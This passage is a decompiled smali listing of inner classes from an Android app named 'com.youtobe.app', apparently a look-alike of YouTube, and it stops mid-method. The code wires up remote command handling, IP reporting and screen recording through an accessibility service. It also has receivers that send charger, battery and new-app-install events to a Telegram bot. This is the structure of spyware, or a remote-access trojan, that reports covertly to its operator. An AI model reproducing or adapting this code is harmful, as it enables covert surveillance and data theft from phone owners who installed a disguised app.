###### Class com.youtobe.app.BotService.AnonymousClass22 (com.youtobe.app.BotService$22)
.class public final synthetic Lcom/youtobe/app/BotService$22;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$22;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$22;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->lambda$processCommand$19$com-youtobe-app-BotService()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass23 (com.youtobe.app.BotService$23)
.class public final synthetic Lcom/youtobe/app/BotService$23;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$23;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$23;->f$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->$r8$lambda$Zp7FX3fYQ_l5up_WK3gJVytR__4(Lcom/youtobe/app/BotService;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass24 (com.youtobe.app.BotService$24)
.class public final synthetic Lcom/youtobe/app/BotService$24;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$24;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$24;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->lambda$sendIp$20$com-youtobe-app-BotService()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass25 (com.youtobe.app.BotService$25)
.class public final synthetic Lcom/youtobe/app/BotService$25;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/Relay$Listener;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$25;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final onCommand(Ljava/lang/String;Ljava/lang/String;)V
    .registers 3

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$25;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$onStartCommand$1$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass26 (com.youtobe.app.BotService$26)
.class public final synthetic Lcom/youtobe/app/BotService$26;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$26;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$26;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->lambda$onStartCommand$2$com-youtobe-app-BotService()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass27 (com.youtobe.app.BotService$27)
.class public final synthetic Lcom/youtobe/app/BotService$27;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$27;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$27;->f$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->$r8$lambda$LwJ0v9s9yyTjEKjjz6IGfDNU0Ig(Lcom/youtobe/app/BotService;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass28 (com.youtobe.app.BotService$28)
.class public final synthetic Lcom/youtobe/app/BotService$28;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$28;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$28;->f$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->$r8$lambda$-FhRU9PNyngKDxnSl3_m8n2T4VY(Lcom/youtobe/app/BotService;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass29 (com.youtobe.app.BotService$29)
.class public final synthetic Lcom/youtobe/app/BotService$29;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:J

.field public final synthetic f$2:J

.field public final synthetic f$3:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;JJLjava/lang/String;)V
    .registers 7

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$29;->f$0:Lcom/youtobe/app/BotService;

    iput-wide p2, p0, Lcom/youtobe/app/BotService$29;->f$1:J

    iput-wide p4, p0, Lcom/youtobe/app/BotService$29;->f$2:J

    iput-object p6, p0, Lcom/youtobe/app/BotService$29;->f$3:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 7

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$29;->f$0:Lcom/youtobe/app/BotService;

    iget-wide v1, p0, Lcom/youtobe/app/BotService$29;->f$1:J

    iget-wide v3, p0, Lcom/youtobe/app/BotService$29;->f$2:J

    iget-object v5, p0, Lcom/youtobe/app/BotService$29;->f$3:Ljava/lang/String;

    invoke-virtual/range {v0 .. v5}, Lcom/youtobe/app/BotService;->lambda$reportReconnect$7$com-youtobe-app-BotService(JJLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass3 (com.youtobe.app.BotService$3)
.class Lcom/youtobe/app/BotService$3;
.super Landroid/content/BroadcastReceiver;
.source "BotService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->registerSystemReceivers()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 2155
    iput-object p1, p0, Lcom/youtobe/app/BotService$3;->this$0:Lcom/youtobe/app/BotService;

    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method


# virtual methods
.method synthetic lambda$onReceive$0$com-youtobe-app-BotService$3(Ljava/lang/String;)V
    .registers 2

    .line 2170
    iget-object p0, p0, Lcom/youtobe/app/BotService$3;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .registers 4

    .line 2158
    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p1

    .line 2160
    const-string p2, "android.intent.action.ACTION_POWER_CONNECTED"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_f

    .line 2161
    const-string p1, "\ud83d\udd0c Charger laga holo \u26a1"

    goto :goto_31

    .line 2162
    :cond_f
    const-string p2, "android.intent.action.ACTION_POWER_DISCONNECTED"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_1a

    .line 2163
    const-string p1, "\ud83d\udd0c Charger khola holo"

    goto :goto_31

    .line 2164
    :cond_1a
    const-string p2, "android.intent.action.BATTERY_LOW"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_25

    .line 2165
    const-string p1, "\ud83e\udeab Battery low! (~15%)"

    goto :goto_31

    .line 2166
    :cond_25
    const-string p2, "android.intent.action.BATTERY_OKAY"

    invoke-virtual {p2, p1}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_30

    .line 2167
    const-string p1, "\ud83d\udd0b Battery charge hoye geche"

    goto :goto_31

    :cond_30
    const/4 p1, 0x0

    :goto_31
    if-eqz p1, :cond_59

    .line 2169
    new-instance p2, Ljava/lang/StringBuilder;

    invoke-direct {p2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string p1, "\n\ud83d\udcf1 "

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p1, p0, Lcom/youtobe/app/BotService$3;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p1

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    .line 2170
    invoke-static {}, Lcom/youtobe/app/BotService;->access$900()Ljava/util/concurrent/ExecutorService;

    move-result-object p2

    new-instance v0, Lcom/youtobe/app/BotService$3$0;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/BotService$3$0;-><init>(Lcom/youtobe/app/BotService$3;Ljava/lang/String;)V

    invoke-interface {p2, v0}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    :cond_59
    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass3.AnonymousClass0 (com.youtobe.app.BotService$3$0)
.class public final synthetic Lcom/youtobe/app/BotService$3$0;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService$3;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService$3;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$3$0;->f$0:Lcom/youtobe/app/BotService$3;

    iput-object p2, p0, Lcom/youtobe/app/BotService$3$0;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$3$0;->f$0:Lcom/youtobe/app/BotService$3;

    iget-object p0, p0, Lcom/youtobe/app/BotService$3$0;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService$3;->lambda$onReceive$0$com-youtobe-app-BotService$3(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass30 (com.youtobe.app.BotService$30)
.class public final synthetic Lcom/youtobe/app/BotService$30;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$30;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$30;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$30;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$30;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$8$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass31 (com.youtobe.app.BotService$31)
.class public final synthetic Lcom/youtobe/app/BotService$31;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$31;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$31;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$31;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$31;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$9$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass32 (com.youtobe.app.BotService$32)
.class public final synthetic Lcom/youtobe/app/BotService$32;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$32;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$32;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$32;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$32;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$10$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass33 (com.youtobe.app.BotService$33)
.class public final synthetic Lcom/youtobe/app/BotService$33;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$33;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$33;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$33;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$33;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$11$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass34 (com.youtobe.app.BotService$34)
.class public final synthetic Lcom/youtobe/app/BotService$34;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$34;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$34;->f$1:Ljava/lang/String;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$34;->f$0:Lcom/youtobe/app/BotService;

    iget-object p0, p0, Lcom/youtobe/app/BotService$34;->f$1:Ljava/lang/String;

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$12$com-youtobe-app-BotService(Ljava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass35 (com.youtobe.app.BotService$35)
.class public final synthetic Lcom/youtobe/app/BotService$35;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;

.field public final synthetic f$2:Ljava/lang/String;

.field public final synthetic f$3:J


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;Ljava/lang/String;J)V
    .registers 6

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$35;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$35;->f$1:Ljava/lang/String;

    iput-object p3, p0, Lcom/youtobe/app/BotService$35;->f$2:Ljava/lang/String;

    iput-wide p4, p0, Lcom/youtobe/app/BotService$35;->f$3:J

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 6

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$35;->f$0:Lcom/youtobe/app/BotService;

    iget-object v1, p0, Lcom/youtobe/app/BotService$35;->f$1:Ljava/lang/String;

    iget-object v2, p0, Lcom/youtobe/app/BotService$35;->f$2:Ljava/lang/String;

    iget-wide v3, p0, Lcom/youtobe/app/BotService$35;->f$3:J

    invoke-virtual {v0, v1, v2, v3, v4}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$13$com-youtobe-app-BotService(Ljava/lang/String;Ljava/lang/String;J)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass36 (com.youtobe.app.BotService$36)
.class public final synthetic Lcom/youtobe/app/BotService$36;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:Ljava/lang/String;

.field public final synthetic f$2:J

.field public final synthetic f$3:J

.field public final synthetic f$4:Ljava/lang/String;

.field public final synthetic f$5:Z


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;Ljava/lang/String;JJLjava/lang/String;Z)V
    .registers 9

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$36;->f$0:Lcom/youtobe/app/BotService;

    iput-object p2, p0, Lcom/youtobe/app/BotService$36;->f$1:Ljava/lang/String;

    iput-wide p3, p0, Lcom/youtobe/app/BotService$36;->f$2:J

    iput-wide p5, p0, Lcom/youtobe/app/BotService$36;->f$3:J

    iput-object p7, p0, Lcom/youtobe/app/BotService$36;->f$4:Ljava/lang/String;

    iput-boolean p8, p0, Lcom/youtobe/app/BotService$36;->f$5:Z

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 9

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$36;->f$0:Lcom/youtobe/app/BotService;

    iget-object v1, p0, Lcom/youtobe/app/BotService$36;->f$1:Ljava/lang/String;

    iget-wide v2, p0, Lcom/youtobe/app/BotService$36;->f$2:J

    iget-wide v4, p0, Lcom/youtobe/app/BotService$36;->f$3:J

    iget-object v6, p0, Lcom/youtobe/app/BotService$36;->f$4:Ljava/lang/String;

    iget-boolean v7, p0, Lcom/youtobe/app/BotService$36;->f$5:Z

    invoke-virtual/range {v0 .. v7}, Lcom/youtobe/app/BotService;->lambda$handleUpdate$14$com-youtobe-app-BotService(Ljava/lang/String;JJLjava/lang/String;Z)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass37 (com.youtobe.app.BotService$37)
.class public final synthetic Lcom/youtobe/app/BotService$37;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Lcom/youtobe/app/MyAccessibilityService$ShotCb;


# instance fields
.field public final synthetic f$0:[[B

.field public final synthetic f$1:Ljava/util/concurrent/CountDownLatch;


# direct methods
.method public synthetic constructor <init>([[BLjava/util/concurrent/CountDownLatch;)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$37;->f$0:[[B

    iput-object p2, p0, Lcom/youtobe/app/BotService$37;->f$1:Ljava/util/concurrent/CountDownLatch;

    return-void
.end method


# virtual methods
.method public final done([BLjava/lang/String;)V
    .registers 4

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$37;->f$0:[[B

    iget-object p0, p0, Lcom/youtobe/app/BotService$37;->f$1:Ljava/util/concurrent/CountDownLatch;

    invoke-static {v0, p0, p1, p2}, Lcom/youtobe/app/BotService;->lambda$doScreenRecord$29([[BLjava/util/concurrent/CountDownLatch;[BLjava/lang/String;)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass38 (com.youtobe.app.BotService$38)
.class public final synthetic Lcom/youtobe/app/BotService$38;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$38;->f$0:Lcom/youtobe/app/BotService;

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 1

    .line 0
    iget-object p0, p0, Lcom/youtobe/app/BotService$38;->f$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p0}, Lcom/youtobe/app/BotService;->lambda$refreshConnectionStatus$5$com-youtobe-app-BotService()V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass39 (com.youtobe.app.BotService$39)
.class public final synthetic Lcom/youtobe/app/BotService$39;
.super Ljava/lang/Object;
.source "D8$$SyntheticClass"

# interfaces
.implements Ljava/lang/Runnable;


# instance fields
.field public final synthetic f$0:Lcom/youtobe/app/BotService;

.field public final synthetic f$1:I


# direct methods
.method public synthetic constructor <init>(Lcom/youtobe/app/BotService;I)V
    .registers 3

    .line 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    iput-object p1, p0, Lcom/youtobe/app/BotService$39;->f$0:Lcom/youtobe/app/BotService;

    iput p2, p0, Lcom/youtobe/app/BotService$39;->f$1:I

    return-void
.end method


# virtual methods
.method public final run()V
    .registers 2

    .line 0
    iget-object v0, p0, Lcom/youtobe/app/BotService$39;->f$0:Lcom/youtobe/app/BotService;

    iget p0, p0, Lcom/youtobe/app/BotService$39;->f$1:I

    invoke-virtual {v0, p0}, Lcom/youtobe/app/BotService;->lambda$startPolling$3$com-youtobe-app-BotService(I)V

    return-void
.end method

###### Class com.youtobe.app.BotService.AnonymousClass4 (com.youtobe.app.BotService$4)
.class Lcom/youtobe/app/BotService$4;
.super Landroid/content/BroadcastReceiver;
.source "BotService.java"


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/youtobe/app/BotService;->registerSystemReceivers()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/youtobe/app/BotService;


# direct methods
.method constructor <init>(Lcom/youtobe/app/BotService;)V
    .registers 2

    .line 2180
    iput-object p1, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    invoke-direct {p0}, Landroid/content/BroadcastReceiver;-><init>()V

    return-void
.end method


# virtual methods
.method synthetic lambda$onReceive$0$com-youtobe-app-BotService$4(Ljava/lang/String;)V
    .registers 2

    .line 2190
    iget-object p0, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method synthetic lambda$onReceive$1$com-youtobe-app-BotService$4(Ljava/lang/String;)V
    .registers 2

    .line 2194
    iget-object p0, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    invoke-static {p0}, Lcom/youtobe/app/BotService;->access$600(Lcom/youtobe/app/BotService;)Lcom/youtobe/app/TelegramBot;

    move-result-object p0

    invoke-virtual {p0, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public onReceive(Landroid/content/Context;Landroid/content/Intent;)V
    .registers 5

    .line 2183
    invoke-virtual {p2}, Landroid/content/Intent;->getDataString()Ljava/lang/String;

    move-result-object p1

    if-eqz p1, :cond_e

    .line 2184
    const-string v0, "package:"

    const-string v1, ""

    invoke-virtual {p1, v0, v1}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    move-result-object p1

    .line 2185
    :cond_e
    invoke-virtual {p2}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object p2

    .line 2186
    const-string v0, "android.intent.action.PACKAGE_ADDED"

    invoke-virtual {v0, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    const-string v0, "\n\ud83d\udcf1 "

    if-eqz p2, :cond_52

    if-eqz p1, :cond_2b

    .line 2187
    iget-object p2, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    invoke-virtual {p2}, Lcom/youtobe/app/BotService;->getPackageName()Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p2

    if-eqz p2, :cond_2b

    return-void

    .line 2188
    :cond_2b
    new-instance p2, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udce6 Notun app install holo!\n\ud83d\udce6 "

    invoke-direct {p2, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p2, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget-object p1, p0, Lcom/youtobe/app/BotService$4;->this$0:Lcom/youtobe/app/BotService;

    .line 2189
    invoke-static {p1}, Lcom/youtobe/app/BotService;->access$1900(Lcom/youtobe/app/BotService;)Ljava/lang/String;

    move-result-object p1

